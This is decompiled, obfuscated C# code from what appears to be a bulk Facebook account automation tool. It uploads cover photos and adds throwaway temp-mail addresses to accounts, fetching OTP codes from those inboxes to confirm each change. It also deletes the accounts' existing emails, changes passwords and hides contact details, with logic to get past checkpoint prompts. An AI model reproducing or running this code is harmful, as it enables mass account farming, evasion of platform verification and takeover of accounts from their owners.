	private int method_27(ref string string_2, int D509E334, string string_3, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_4, string BC0135BC)
	{
		string_2 = "Fail";
		string text = gclass8_0.method_1("txtPathFolder");
		bool flag = gclass8_0.method_5("ckbXoaAnhDaDung");
		bool flag2 = gclass8_0.method_5("ckbSkipIfHave");
		bool flag3 = gclass8_0.method_5("ckbUuTienMbasic");
		bool flag4 = false;
		string text2 = "";
		if (!Directory.Exists(text) || GClass6.D32638B4(text).Count == 0)
		{
			string_2 = "Fail (Empty Image)";
		}
		else
		{
			lock (C4151FAF)
			{
				if (!C4151FAF.ContainsKey(BC0135BC))
				{
					C4151FAF.Add(BC0135BC, GClass6.D32638B4(text));
				}
			}
			if (C4151FAF[BC0135BC].Count == 0)
			{
				string_2 = "Fail (Empty Image)";
			}
			else
			{
				string text3 = string_3 + GClass18.EB2AF72C("Đang") + " " + string_4 + ": ";
				method_123(D509E334, text3 + GClass18.EB2AF72C("Đang chạy..."));
				try
				{
					while (true)
					{
						if (!flag3)
						{
							a00DA00E_0.method_14("https://m.facebook.com/profile.php");
						}
						else
						{
							a00DA00E_0.method_14("https://mbasic.facebook.com/profile.php");
						}
						a00DA00E_0.method_40(2.0);
						int num = a00DA00E_0.method_122();
						if (num == 1)
						{
							continue;
						}
						if (new List<int> { -3, -2, -1, 2 }.Contains(num))
						{
							break;
						}
						int num2 = a00DA00E_0.C3250D05();
						if (num2 == 1)
						{
							if (!flag4)
							{
								flag4 = true;
								a00DA00E_0.method_48();
								if (a00DA00E_0.B33FF529() == 1)
								{
									continue;
								}
							}
							a00DA00E_0.method_54();
						}
						else if (a00DA00E_0.method_13().Contains("facebook.com/si/actor_experience/actor_gateway"))
						{
							a00DA00E_0.method_55();
							continue;
						}
						if (flag)
						{
							lock (C4151FAF[BC0135BC])
							{
								while (string.IsNullOrEmpty(text2) && C4151FAF[BC0135BC].Count != 0)
								{
									text2 = C4151FAF[BC0135BC].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
									C4151FAF[BC0135BC].Remove(text2);
									if (!File.Exists(text2))
									{
										text2 = "";
									}
								}
							}
						}
						else
						{
							while (string.IsNullOrEmpty(text2) && C4151FAF[BC0135BC].Count != 0)
							{
								text2 = C4151FAF[BC0135BC].OrderBy((string F38BF128) => Guid.NewGuid()).FirstOrDefault();
								if (!File.Exists(text2))
								{
									C4151FAF[BC0135BC].Remove(text2);
									text2 = "";
								}
							}
						}
						if (string.IsNullOrEmpty(text2))
						{
							string_2 = "Fail (Empty Image)";
							break;
						}
						if (num2 == 1 || num2 == 3)
						{
							if (num2 == 3 && flag2 && a00DA00E_0.method_28("#profile_cover_photo_container>a"))
							{
								string_2 = "Success";
								break;
							}
							bool flag5 = a00DA00E_0.method_102("", text2);
							string_2 = (flag5 ? "Success" : "Fail");
							break;
						}
						int tickCount = Environment.TickCount;
						do
						{
							string text4 = a00DA00E_0.D817272A(0.0, new List<string> { "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/profile\\\\\\\\/cover\\\\\\\\/choose_photo\"]" });
							string text5 = text4;
							string text6 = text5;
							if (text6 == "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/profile\\\\\\\\/cover\\\\\\\\/choose_photo\"]")
							{
								if (a00DA00E_0.method_28("[href^=\"/timeline/cover/dialog/\"]"))
								{
									a00DA00E_0.FB967934("[href^=\"/timeline/cover/dialog/\"]");
								}
								else if (a00DA00E_0.method_28("#nuxPicFileInput"))
								{
									text4 = "#nuxPicFileInput_preview";
									if (!a00DA00E_0.method_9(text4, "style").Contains("blob"))
									{
										a00DA00E_0.DF8C060A("#nuxPicFileInput", text2);
										a00DA00E_0.method_40(2.0);
									}
									else
									{
										text4 = "#nuxUploadPhotoButton button";
										a00DA00E_0.FB967934(text4);
										if (a00DA00E_0.D38FD12D(text4, 60))
										{
											a00DA00E_0.method_40(2.0);
											string_2 = "Success";
											if (flag)
											{
												GClass6.smethod_66(text2);
											}
											break;
										}
									}
								}
								else
								{
									if (flag2 && a00DA00E_0.method_28("[data-sigil=\"cover-photo\"]>a"))
									{
										string_2 = "Success";
										break;
									}
									a00DA00E_0.FB967934(text4);
								}
							}
							a00DA00E_0.method_40(2.0);
						}
						while (Environment.TickCount - tickCount < 300000);
						break;
					}
				}
				catch
				{
				}
			}
		}
		if (string_2 == "Success" && flag)
		{
			GClass6.smethod_66(text2);
		}
		if (flag4)
		{
			a00DA00E_0.method_49();
		}
		return 1;
	}

	private int method_28(ref string F49BA311, ref string string_2, int BA0F1FB3, string EE252537, A00DA00E a00DA00E_0, GClass8 BE3183BA, string BB0ABA07, string string_3)
	{
		a00DA00E_0.B33FF529();
		bool flag = BE3183BA.method_5("ckbAddMail");
		int num = 6;
		int num2 = BE3183BA.method_4("cbbTypeMail");
		int c61E5B = BE3183BA.method_4("nudDelayOtp", 120);
		string input = "";
		string text = "";
		bool flag2;
		int num3;
		string text4;
		bool flag5;
		string text2;
		string text23;
		string text12;
		string text13;
		string text22;
		int num6;
		int num7;
		GClass0 gClass;
		int num9;
		switch (num2)
		{
		case 1:
		{
			List<string> list6 = BE3183BA.method_3("lstMailDomain");
			if (list6.Count == 0)
			{
				break;
			}
			input = list6.smethod_7();
			goto default;
		}
		case 2:
		{
			List<string> list5 = BE3183BA.method_3("lstDomain");
			if (list5.Count == 0)
			{
				break;
			}
			text = list5.smethod_7();
			goto default;
		}
		case 3:
		{
			List<string> list4 = BE3183BA.method_3("lstDomainUnlimitMail");
			if (list4.Count == 0)
			{
				list4.Add("otpgmail.com");
			}
			text = list4.smethod_7();
			goto default;
		}
		case 4:
			text = a00DA00E_0.RunCodeChrome("GetDomainMailTula()");
			goto default;
		case 5:
			text = "hotmail9.com";
			goto default;
		case 6:
		{
			List<string> list3 = BE3183BA.method_3("lstDomain1secmail");
			if (list3.Count == 0)
			{
				list3.Add("1secmail.com");
			}
			text = list3.smethod_7();
			goto default;
		}
		case 7:
		{
			List<string> list2 = BE3183BA.method_3("lstDomainMailtm");
			if (list2.Count == 0)
			{
				list2.Add("starmail.net");
			}
			text = list2.smethod_7();
			goto default;
		}
		case 8:
		{
			List<string> list = BE3183BA.method_3("lstDomainDonglaomail");
			if (list.Count == 0)
			{
				list.Add("cristionel.com");
			}
			text = list.smethod_7();
			goto default;
		}
		default:
			{
				flag2 = BE3183BA.method_5("ckbXoaMailCu");
				num3 = 3;
				text4 = BE3183BA.method_1("txtNewPass");
				flag5 = BE3183BA.method_5("ckbAnMail");
				method_132(BA0F1FB3, "cId");
				text2 = method_132(BA0F1FB3, "cEmail").ToLower().Trim();
				text23 = a00DA00E_0.method_36();
				if (flag)
				{
					method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Add mail...");
					text12 = "";
					text13 = "";
					text22 = "";
					switch (num2)
					{
					case 0:
						break;
					case 1:
						goto IL_038f;
					case 3:
						goto IL_042c;
					case 5:
						goto IL_0466;
					default:
						goto IL_049d;
					case 7:
						goto IL_04a8;
					}
					lock (EEA8291B)
					{
						while (text12 == "")
						{
							if (EEA8291B[string_3].Count != 0)
							{
								int index = 0;
								string[] array = EEA8291B[string_3][0].Split('|');
								if (array.Length > 1)
								{
									text12 = array[0].ToLower().Trim();
									text13 = array[1].Trim();
									if (array.Length > 3)
									{
										text22 = array[2].Trim() + "|" + array[3].Trim();
									}
								}
								EEA8291B[string_3].RemoveAt(index);
								method_7(EEA8291B, "lstHotmail");
								continue;
							}
							F49BA311 = "Fail (Hết mail)";
							E638E032.smethod_4(E0B0C4B5: true);
							goto end_IL_0053;
						}
					}
					goto IL_04df;
				}
				goto IL_1046;
			}
			IL_1046:
			if (flag2)
			{
				if (text2 == "")
				{
					break;
				}
				string text3 = method_132(BA0F1FB3, "cPassword");
				if (text3 == "")
				{
					string_2 = "Fail (No pass)";
					break;
				}
				method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Remove mail...");
				if (num3 == 0)
				{
					string json = a00DA00E_0.EC88D384(text3, text2);
					JObject jObject = JObject.Parse(json);
					if (Convert.ToBoolean(jObject["success"]))
					{
						string_2 = "Success";
						break;
					}
					string_2 = "Fail";
					switch (jObject["error"]!.ToString())
					{
					case "cant_remove_mail":
						string_2 = string_2 + " (" + GClass18.EB2AF72C("Không thể xóa mail") + ")";
						break;
					case "checkpoint":
						string_2 += " (Checkpoint)";
						method_124(BA0F1FB3, "Checkpoint");
						break;
					case "changed_pass":
						string_2 += " (Sai pass)";
						method_124(BA0F1FB3, "Changed pass");
						break;
					}
				}
				else if (num3 == 1)
				{
					string string_4 = text4.smethod_1(2);
					if (text4.Trim() == "")
					{
						string_4 = DateTime.Now.ToString("yyMMdd") + "changepass" + GClass6.smethod_45(3);
					}
					if (!method_32(BA0F1FB3, a00DA00E_0, ref string_2, text2, text3, string_4))
					{
						break;
					}
				}
				else
				{
					if (num3 == 2)
					{
						a00DA00E_0.B33FF529();
						a00DA00E_0.method_48();
						while (true)
						{
							a00DA00E_0.method_14("https://www.facebook.com/settings?tab=account&section=email");
							a00DA00E_0.method_40(2.0);
							a00DA00E_0.method_54();
							a00DA00E_0.EC2DDB08.SwitchTo().Frame(0);
							if (text2 != "")
							{
								int num4 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('[ajaxify*=\"/settings/account/email/primary\"]').length").ToString());
								for (int i = 0; i < num4; i++)
								{
									string value = text2.Replace("@", "%40");
									string text5 = a00DA00E_0.method_16("return document.querySelectorAll('[ajaxify*=\"/settings/account/email/primary\"]')[" + i + "].getAttribute('ajaxify')").ToString();
									if (!text5.Contains(value))
									{
										continue;
									}
									a00DA00E_0.F51C9FAA("[ajaxify*=\"/settings/account/email/primary\"]|" + i);
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.method_28("[type=\"password\"]", 5.0))
									{
										a00DA00E_0.D4AB1315("[type=\"password\"]", text3);
										a00DA00E_0.method_40(1.0);
										a00DA00E_0.method_23("[type=\"password\"]");
										a00DA00E_0.method_40(3.0);
										try
										{
											a00DA00E_0.EC2DDB08.SwitchTo().Frame(0);
										}
										catch
										{
										}
									}
								}
							}
							int num5 = 0;
							string text6;
							for (int j = 0; j < 10; j++)
							{
								text6 = a00DA00E_0.D817272A(5.0, new List<string> { ".SettingsEmailPendingCancel", "[ajaxify*=\"/email/remove\"]", ".fsm.fwn.fcg" });
								switch (text6)
								{
								case "[ajaxify*=\"/email/remove\"]":
									break;
								case ".fsm.fwn.fcg":
									goto IL_138f;
								case ".SettingsEmailPendingCancel":
									goto IL_1423;
								default:
									goto IL_157e;
								}
								a00DA00E_0.DC108C3D(text6);
								a00DA00E_0.method_40(1.0);
								a00DA00E_0.E4A9D981(text6);
								a00DA00E_0.method_40(1.0);
								if (a00DA00E_0.method_28("#ajax_password", 5.0))
								{
									if (num5 > 2 || a00DA00E_0.method_28("[role=\"dialog\"] .uiBoxRed"))
									{
										goto IL_1566;
									}
									num5++;
									a00DA00E_0.D4AB1315("#ajax_password", text3);
									a00DA00E_0.method_40(1.0);
									a00DA00E_0.method_23("#ajax_password");
								}
								a00DA00E_0.method_40(1.0);
								continue;
								IL_138f:
								if (a00DA00E_0.F9AC8B01(text6) > 2)
								{
									a00DA00E_0.method_16("document.querySelectorAll('.fsm.fwn.fcg')[1].parentNode.querySelectorAll('a')[1].click()");
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.method_28("#ajax_password", 5.0))
									{
										a00DA00E_0.D4AB1315("#ajax_password", text3);
										a00DA00E_0.method_40(1.0);
										a00DA00E_0.method_23("#ajax_password");
									}
									a00DA00E_0.method_40(1.0);
								}
							}
							break;
							IL_1423:
							a00DA00E_0.DC108C3D(text6);
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.E4A9D981(text6);
							a00DA00E_0.method_40(1.0);
						}
						goto IL_157e;
					}
					bool flag3 = false;
					try
					{
						string text7 = "";
						string text8 = "";
						for (int k = 0; k < 4; k++)
						{
							string json2 = a00DA00E_0.method_130(text2, text7);
							JObject jObject2 = JObject.Parse(json2);
							if (Convert.ToBoolean(jObject2["success"]))
							{
								a00DA00E_0.F49F5326();
								k = 0;
								continue;
							}
							string text9 = jObject2["error"]!.ToString();
							if (!(text9 == "not_found_email"))
							{
								if (text9 == "continue" || text9 == "block")
								{
									continue;
								}
								if (!text9.StartsWith("otp"))
								{
									break;
								}
								string text10 = text9.Split('|')[1];
								if (a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) == text10.Substring(text10.IndexOf('@') - 1, 3))
								{
									method_123(BA0F1FB3, EE252537 + "Get otp...");
									text7 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text8);
								}
								else
								{
									if (!(a00DA00E_0.EE056F36.Substring(a00DA00E_0.EE056F36.IndexOf('@') - 1, 3) == text10.Substring(text10.IndexOf('@') - 1, 3)))
									{
										MatchCollection matchCollection = Regex.Matches(a00DA00E_0.method_5(), "{\"contact_point_type\":\"EMAIL\",\"normalized_contact_point\":\"(.*?)\"");
										foreach (Match item in matchCollection)
										{
											string text11 = item.Groups[1].Value.Replace("\\u0040", "@");
											if (!(text11.Substring(text11.IndexOf('@') - 1, 3) == text10.Substring(text10.IndexOf('@') - 1, 3)))
											{
												continue;
											}
											method_123(BA0F1FB3, EE252537 + "Get otp...");
											text7 = F2AFC01F.GetOtpFromEmail(1, text11, "", "", 60, "", text8);
											if (text7 == "empty_pass_email")
											{
												continue;
											}
											goto IL_1818;
										}
										string_2 = "Fail (" + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + ")";
										goto end_IL_0053;
									}
									method_123(BA0F1FB3, EE252537 + "Get otp...");
									text7 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.EE056F36, a00DA00E_0.String_8, a00DA00E_0.AD858937, 60, "", text8);
								}
								goto IL_1818;
							}
							flag3 = true;
							break;
							IL_1818:
							if (!(text7 == "fail"))
							{
								if (!(text7 == ""))
								{
									if (text7 == text8)
									{
										text7 = "";
									}
									else
									{
										text8 = text7;
									}
									continue;
								}
								string_2 = "Fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
								goto end_IL_0053;
							}
							string_2 = "Fail (" + GClass18.EB2AF72C("Không thể kết nối mail!") + ")";
							goto end_IL_0053;
						}
					}
					catch (Exception)
					{
					}
					string_2 = (flag3 ? "Success" : "Fail");
				}
			}
			goto IL_18da;
			IL_04a8:
			text12 = F2AFC01F.smethod_10(text);
			text13 = GClass6.smethod_87(8, "a_A_0");
			if (F2AFC01F.CreateMailtm(text12, text13) != "true")
			{
				F49BA311 = "Fail (Không thê\u0309 ta\u0323o hotmail9)";
				break;
			}
			goto IL_04df;
			IL_0466:
			text12 = F2AFC01F.smethod_10(text);
			text13 = GClass6.smethod_87(8, "a_A_0");
			if (MaxCareLibPro.Hotmail9.CreateHotmail9(text12, text13) != "true")
			{
				F49BA311 = "Fail (Không thê\u0309 ta\u0323o hotmail9)";
				break;
			}
			goto IL_04df;
			IL_049d:
			text12 = F2AFC01F.smethod_10(text);
			goto IL_04df;
			IL_042c:
			text12 = F2AFC01F.smethod_10(text);
			text13 = GClass6.smethod_87(8, "a_A_0");
			if (F2AFC01F.CCB803B5(text12, text13) != "true")
			{
				F49BA311 = "Fail (Không thê\u0309 ta\u0323o unlimit email)";
				break;
			}
			goto IL_04df;
			IL_04df:
			num6 = 0;
			num7 = 3;
			gClass = new GClass0(a00DA00E_0.method_35(), Class21.smethod_0(), a00DA00E_0.String_9, a00DA00E_0.Int32_1);
			if (num == 0)
			{
				if (!a00DA00E_0.method_67(text12))
				{
					F49BA311 = "Fail";
					break;
				}
				if (!a00DA00E_0.method_131(text12))
				{
					break;
				}
			}
			else if (num == 5)
			{
				if (!a00DA00E_0.C49E6610(text12))
				{
					F49BA311 = "Fail";
					break;
				}
				if (!a00DA00E_0.method_131(text12))
				{
					break;
				}
			}
			else if (num == 3)
			{
				string text14 = method_132(BA0F1FB3, "cPassword");
				if (text14 == "")
				{
					F49BA311 = "Fail (No pass)";
					break;
				}
				a00DA00E_0.B33FF529();
				a00DA00E_0.method_14("https://m.facebook.com/ntdelegatescreen/?params=%7B%22entry-point%22%3A%22profile%22%2C%22screen-id%22%3A%22[%5C%22tl0zxv%3A0%5C%22%2Cnull]%22%7D&path=%2Fcontacts%2Fmanagement%2F");
				a00DA00E_0.method_40(2.0);
				if (a00DA00E_0.method_16("var isOk=0; document.querySelectorAll('[data-nt=\"NT:DECOR\"]>div').forEach(e => {if(e.innerText!='' && e.innerText.toLowerCase().includes('email')) {isOk=1;e.click();return;}}); return isOk+'';").ToString() == "0")
				{
					break;
				}
				if (a00DA00E_0.method_28("[name=\"email\"]", 30.0))
				{
					a00DA00E_0.method_40(1.0);
					a00DA00E_0.D4AB1315("[name=\"email\"]", text12);
					a00DA00E_0.method_40(1.0);
					if (a00DA00E_0.method_28("[name=\"save_password\"]"))
					{
						a00DA00E_0.D4AB1315("[name=\"save_password\"]", text14);
						a00DA00E_0.method_40(1.0);
					}
					a00DA00E_0.F51C9FAA("[name=\"save\"]");
					a00DA00E_0.D38FD12D("[name=\"email\"]", 60);
					a00DA00E_0.method_40(2.0);
					if (a00DA00E_0.method_28("[name=\"pass\"]"))
					{
						F49BA311 = "Fail (Sai pass)";
						method_124(BA0F1FB3, "Changed pass");
						break;
					}
				}
				string text15 = a00DA00E_0.method_46("https://m.facebook.com/ntdelegatescreen/?params=%7B%22entry-point%22%3A%22settings%22%7D&path=%2Fcontacts%2Fmanagement%2F");
				if (!text15.ToLower().Contains(text12.B7ADB703()))
				{
					F49BA311 = "Fail";
					break;
				}
			}
			else if (num == 1)
			{
				string text16 = method_132(BA0F1FB3, "cPassword");
				if (text16 == "")
				{
					F49BA311 = "Fail (No pass)";
					break;
				}
				string b0A2549A = text4.smethod_1(1);
				if (text4.Trim() == "")
				{
					b0A2549A = DateTime.Now.ToString("yyMMdd") + "changepass" + GClass6.smethod_45(3);
				}
				if (!E62511AA(BA0F1FB3, a00DA00E_0, ref F49BA311, text12, text16, b0A2549A))
				{
					break;
				}
			}
			else if (num == 4)
			{
				string text17 = method_132(BA0F1FB3, "cPassword");
				if (text17 == "")
				{
					F49BA311 = "Fail (No pass)";
					break;
				}
				a00DA00E_0.method_14("https://mbasic.facebook.com/profile.php?eav=&v=info&ref_component=mbasic_home_header&ref_page=%2Fwap%2Fhome.php&refid=8&paipv=0");
				a00DA00E_0.method_40(2.0);
				if (!a00DA00E_0.FB967934("[href^=\"/settings/email/\"]") || !a00DA00E_0.FB967934("[href^=\"/settings/email/add\"]"))
				{
					break;
				}
				if (a00DA00E_0.method_28("[name=\"email\"]", 30.0))
				{
					a00DA00E_0.method_40(1.0);
					a00DA00E_0.D4AB1315("[name=\"email\"]", text12);
					a00DA00E_0.method_40(1.0);
					if (a00DA00E_0.method_28("[name=\"save_password\"]"))
					{
						a00DA00E_0.D4AB1315("[name=\"save_password\"]", text17);
						a00DA00E_0.method_40(1.0);
					}
					a00DA00E_0.F51C9FAA("[name=\"save\"]");
					a00DA00E_0.D38FD12D("[name=\"email\"]", 60);
					a00DA00E_0.method_40(2.0);
					if (a00DA00E_0.method_28("[name=\"pass\"]"))
					{
						F49BA311 = "Fail (Sai pass)";
						method_124(BA0F1FB3, "Changed pass");
						break;
					}
				}
				string text18 = "";
				text18 = ((num != 4) ? a00DA00E_0.method_46("https://m.facebook.com/ntdelegatescreen/?params=%7B%22entry-point%22%3A%22settings%22%7D&path=%2Fcontacts%2Fmanagement%2F") : a00DA00E_0.method_46("https://mbasic.facebook.com/settings/email/"));
				if (!text18.ToLower().Contains(text12.B7ADB703()))
				{
					F49BA311 = "Fail";
					break;
				}
			}
			else if (num == 6)
			{
				string text19 = method_29(BA0F1FB3, EE252537, a00DA00E_0, text12);
				if (text19 != "true")
				{
					F49BA311 = "Fail (" + text19 + ")";
					break;
				}
			}
			else if (num == 7)
			{
				string text20 = method_30(gClass, a00DA00E_0.String_3, text12);
				if (text20 != "true")
				{
					F49BA311 = "Fail (" + text20 + ")";
					break;
				}
			}
			while (true)
			{
				method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Get otp...");
				if (num6 < num7)
				{
					num6++;
					string text21 = "";
					text21 = num2 switch
					{
						2 => F2AFC01F.E0853D99(0, text12, c61E5B, text23, ""), 
						1 => F2AFC01F.smethod_0(0, input, text12, text23, c61E5B), 
						_ => F2AFC01F.GetOtpFromEmail(0, text12, text13, text22, c61E5B, text23, ""), 
					};
					method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Get otp: " + text21);
					if (!(text21 == "not connect") && !(text21 == "fail"))
					{
						if (text21.Trim() == "")
						{
							switch (num)
							{
							case 1:
								a00DA00E_0.F51C9FAA("[name=\"resend_code\"]");
								continue;
							case 4:
							{
								a00DA00E_0.method_14("https://mbasic.facebook.com/entercode.php?cp=" + text12.B7ADB703() + "&source_verified=m_settings&redirect_to_unified_contact_setting_page");
								string text25 = "a[href*=\"/entercode.php\"]";
								if (a00DA00E_0.method_28(text25, 30.0))
								{
									a00DA00E_0.method_40(2.0);
									a00DA00E_0.FB967934(text25);
								}
								continue;
							}
							case 6:
							{
								string text26 = method_29(BA0F1FB3, EE252537, a00DA00E_0, text12);
								if (!(text26 != "true"))
								{
									continue;
								}
								F49BA311 = "Fail (" + text26 + ")";
								break;
							}
							case 7:
							{
								string text24 = method_30(gClass, a00DA00E_0.String_3, text12);
								if (!(text24 != "true"))
								{
									continue;
								}
								F49BA311 = "Fail (" + text24 + ")";
								break;
							}
							default:
								if (a00DA00E_0.method_131(text12))
								{
									continue;
								}
								break;
							}
							break;
						}
						method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Submit otp...");
						string text27 = "https://www.facebook.com/";
						if (num == 1 && flag2 && num3 == 1)
						{
							string text28 = "";
							text28 = ((!GClass6.A634CC94(text21)) ? Regex.Match(text21, "c=(\\d+)&").Groups[1].Value : text21);
							a00DA00E_0.D4AB1315("[name=\"code\"]", text28);
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.F51C9FAA("button[name=\"submit[Confirm]\"]");
							a00DA00E_0.method_40(1.0);
							flag2 = false;
						}
						else
						{
							switch (num)
							{
							case 7:
							{
								string text30 = "";
								method_30(F62F1CB4: (!GClass6.A634CC94(text21)) ? Regex.Match(text21, "c=(\\d+)&").Groups[1].Value : text21, gclass0_0: gClass, string_2: a00DA00E_0.String_3, F0939F91: text12);
								break;
							}
							case 6:
							{
								string text29 = "";
								text29 = ((!GClass6.A634CC94(text21)) ? Regex.Match(text21, "c=(\\d+)&").Groups[1].Value : text21);
								a00DA00E_0.FC35740A(text12, text29);
								break;
							}
							default:
							{
								if (GClass6.A634CC94(text21))
								{
									if (!a00DA00E_0.method_28("[action^=\"/entercode.php\"] [name=\"code\"]"))
									{
										a00DA00E_0.method_14("https://mbasic.facebook.com/entercode.php?cp=" + text12.B7ADB703() + "&source_verified=m_settings&redirect_to_unified_contact_setting_page");
									}
									a00DA00E_0.D4AB1315("[action^=\"/entercode.php\"] [name=\"code\"]", text21);
									a00DA00E_0.method_40(1.0);
									a00DA00E_0.F51C9FAA("[action^=\"/entercode.php\"] [type=\"submit\"]");
									break;
								}
								if (a00DA00E_0.C3250D05() == 3)
								{
									text27 = "https://mbasic.facebook.com/";
								}
								text21 = text21.Replace("https://www.facebook.com/", text27);
								string input2 = a00DA00E_0.method_46(text21);
								string value2 = Regex.Match(input2, "href=\"(/confirmcontact.php.*?)\"").Groups[1].Value;
								if (value2 != "")
								{
									value2 = value2.Replace("&amp;", "&");
									input2 = a00DA00E_0.method_46(text27.TrimEnd('/') + value2);
								}
								break;
							}
							}
						}
						bool flag4;
						if (!(flag4 = a00DA00E_0.method_61(D1287937: true).Contains(text12)))
						{
							flag4 = a00DA00E_0.F109DFB5().Contains(text12);
						}
						if (!flag4)
						{
							int num8 = a00DA00E_0.method_122();
							if (new List<int> { -3, -2, -1, 2 }.Contains(num8))
							{
								break;
							}
							if (num8 == 1)
							{
								flag4 = a00DA00E_0.F109DFB5().Contains(text12);
							}
							if (!flag4)
							{
								continue;
							}
						}
						goto IL_0ebc;
					}
					F49BA311 = "Fail (Cannot connect Mail)";
					break;
				}
				F49BA311 = "Fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
				break;
			}
			break;
			IL_038f:
			text12 = GClass6.smethod_65((from string_0 in Class21.smethod_2()
				orderby Guid.NewGuid()
				select string_0).First() + (from string_0 in Class21.smethod_4()
				orderby Guid.NewGuid()
				select string_0).First()).Replace(" ", "").ToLower() + GClass6.smethod_45(6) + Regex.Match(input, "@\\w+.\\w+").Value;
			goto IL_04df;
			IL_157e:
			a00DA00E_0.method_49();
			goto IL_18da;
			IL_0ebc:
			method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Submit otp ok...");
			switch (num)
			{
			case 3:
				a00DA00E_0.method_14("https://m.facebook.com/ntdelegatescreen/?params=%7B%22entry-point%22%3A%22profile%22%2C%22screen-id%22%3A%22[%5C%22__ntid%3Aenp3zo%3A0__%5C%22%2Cnull]%22%7D&path=%2Fcontacts%2Fmanagement%2F");
				a00DA00E_0.method_40(2.0);
				if (a00DA00E_0.FB967934("//div[text()=\"" + text12 + "\"]"))
				{
					string text31 = "button[data-nt=\"FB:FDS_TETRA_BUTTON\"]";
					if (a00DA00E_0.method_28(text31, 30.0))
					{
						a00DA00E_0.F51C9FAA(text31);
						a00DA00E_0.D38FD12D(text31, 30);
						a00DA00E_0.method_40(2.0);
					}
				}
				break;
			case 7:
				method_31(gClass, text12);
				break;
			}
			F49BA311 = "Success";
			A5325FBA(BA0F1FB3, "cEmail", text12, "email");
			if (!E638E032.bool_0 || !text12.Contains("@otpgmail.com") || !(text13 == ""))
			{
			}
			A5325FBA(BA0F1FB3, "cPassMail", text13, "passmail");
			A5325FBA(BA0F1FB3, "cOAuth2", text22, "backup");
			method_127(BA0F1FB3, "cMailRecovery", "");
			method_127(BA0F1FB3, "cPassMailRecovery", "");
			text2 = text12;
			a00DA00E_0.EE056F36 = a00DA00E_0.ECA5A53F;
			a00DA00E_0.String_8 = a00DA00E_0.String_6;
			a00DA00E_0.AD858937 = a00DA00E_0.String_7;
			a00DA00E_0.ECA5A53F = text12;
			a00DA00E_0.String_6 = text13;
			a00DA00E_0.String_7 = text22;
			goto IL_1046;
			IL_1566:
			string_2 = "Fail (Sai pass)";
			method_124(BA0F1FB3, "Changed pass");
			break;
			IL_18da:
			if (!flag5)
			{
				break;
			}
			method_123(BA0F1FB3, EE252537 + GClass18.EB2AF72C("Đang") + " Hide mail...");
			a00DA00E_0.method_14("https://m.facebook.com/settings/email/");
			a00DA00E_0.method_40(2.0);
			num9 = a00DA00E_0.F9AC8B01("a[data-store*=\"privacy\"]");
			for (int l = 0; l < num9; l++)
			{
				if (a00DA00E_0.method_16($"return document.querySelectorAll('a[data-store*=\"privacy\"]')[{l}].getAttribute('data-store').includes('286958161406148')").ToString().ToLower() == "false")
				{
					a00DA00E_0.FB967934("a[data-store*=\"privacy\"]|" + l);
					a00DA00E_0.method_40(2.0);
					a00DA00E_0.FB967934("label[data-store*=\"286958161406148\"]");
					a00DA00E_0.method_40(1.0);
				}
			}
			break;
			end_IL_0053:
			break;
		}
		return 1;
	}

	private string method_29(int int_3, string DC886036, A00DA00E a00DA00E_0, string string_2)
	{
		string text = "";
		string text2 = "";
		string text3 = "";
		for (int i = 0; i < 4; i++)
		{
			string json = a00DA00E_0.A7399C26(string_2, text);
			JObject jObject = JObject.Parse(json);
			if (!Convert.ToBoolean(jObject["success"]))
			{
				text3 = jObject["error"]!.ToString();
				if (!(text3 == "continue") && !(text3 == "block"))
				{
					if (!text3.StartsWith("otp"))
					{
						break;
					}
					if (a00DA00E_0.ECA5A53F == "")
					{
						return GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool");
					}
					string text4 = text3.Split('|')[1];
					if (a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) != text4.Substring(text4.IndexOf('@') - 1, 3))
					{
						return GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool");
					}
					method_123(int_3, DC886036 + "Get otp...");
					text = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text2);
					if (text == "fail")
					{
						return GClass18.EB2AF72C("Không thể kết nối mail!");
					}
					if (text == "")
					{
						return GClass18.EB2AF72C("Không lấy được otp!");
					}
					if (text == text2)
					{
						text = "";
					}
					else
					{
						text2 = text;
					}
				}
				continue;
			}
			return "true";
		}
		if (text3 == "block")
		{
			return text3;
		}
		return "false";
	}

	private string method_30(GClass0 gclass0_0, string string_2, string F0939F91, string F62F1CB4 = "")
	{
		int num = 10;
		string dEA907A;
		while (true)
		{
			dEA907A = gclass0_0.method_1("https://m.facebook.com/login_alerts/add/email/");
			string text = GClass6.A180121F(dEA907A, "name=\"fb_dtsg\" value=\"(.*?)\"");
			string text2 = GClass6.A180121F(dEA907A, "name=\"jazoest\" value=\"(.*?)\"");
			if (!(text == ""))
			{
				dEA907A = gclass0_0.FD34810C("https://m.facebook.com/login_alerts/add/email/write/", "jazoest=" + text2 + "&fb_dtsg=" + text + "&new_email=" + F0939F91);
				if (dEA907A.Contains("/login_alerts/add/email/write/"))
				{
					return "wrong_email";
				}
				if (!dEA907A.Contains("facebook.com/password/reauth"))
				{
					break;
				}
				if (string_2 == "")
				{
					return "empty_pass";
				}
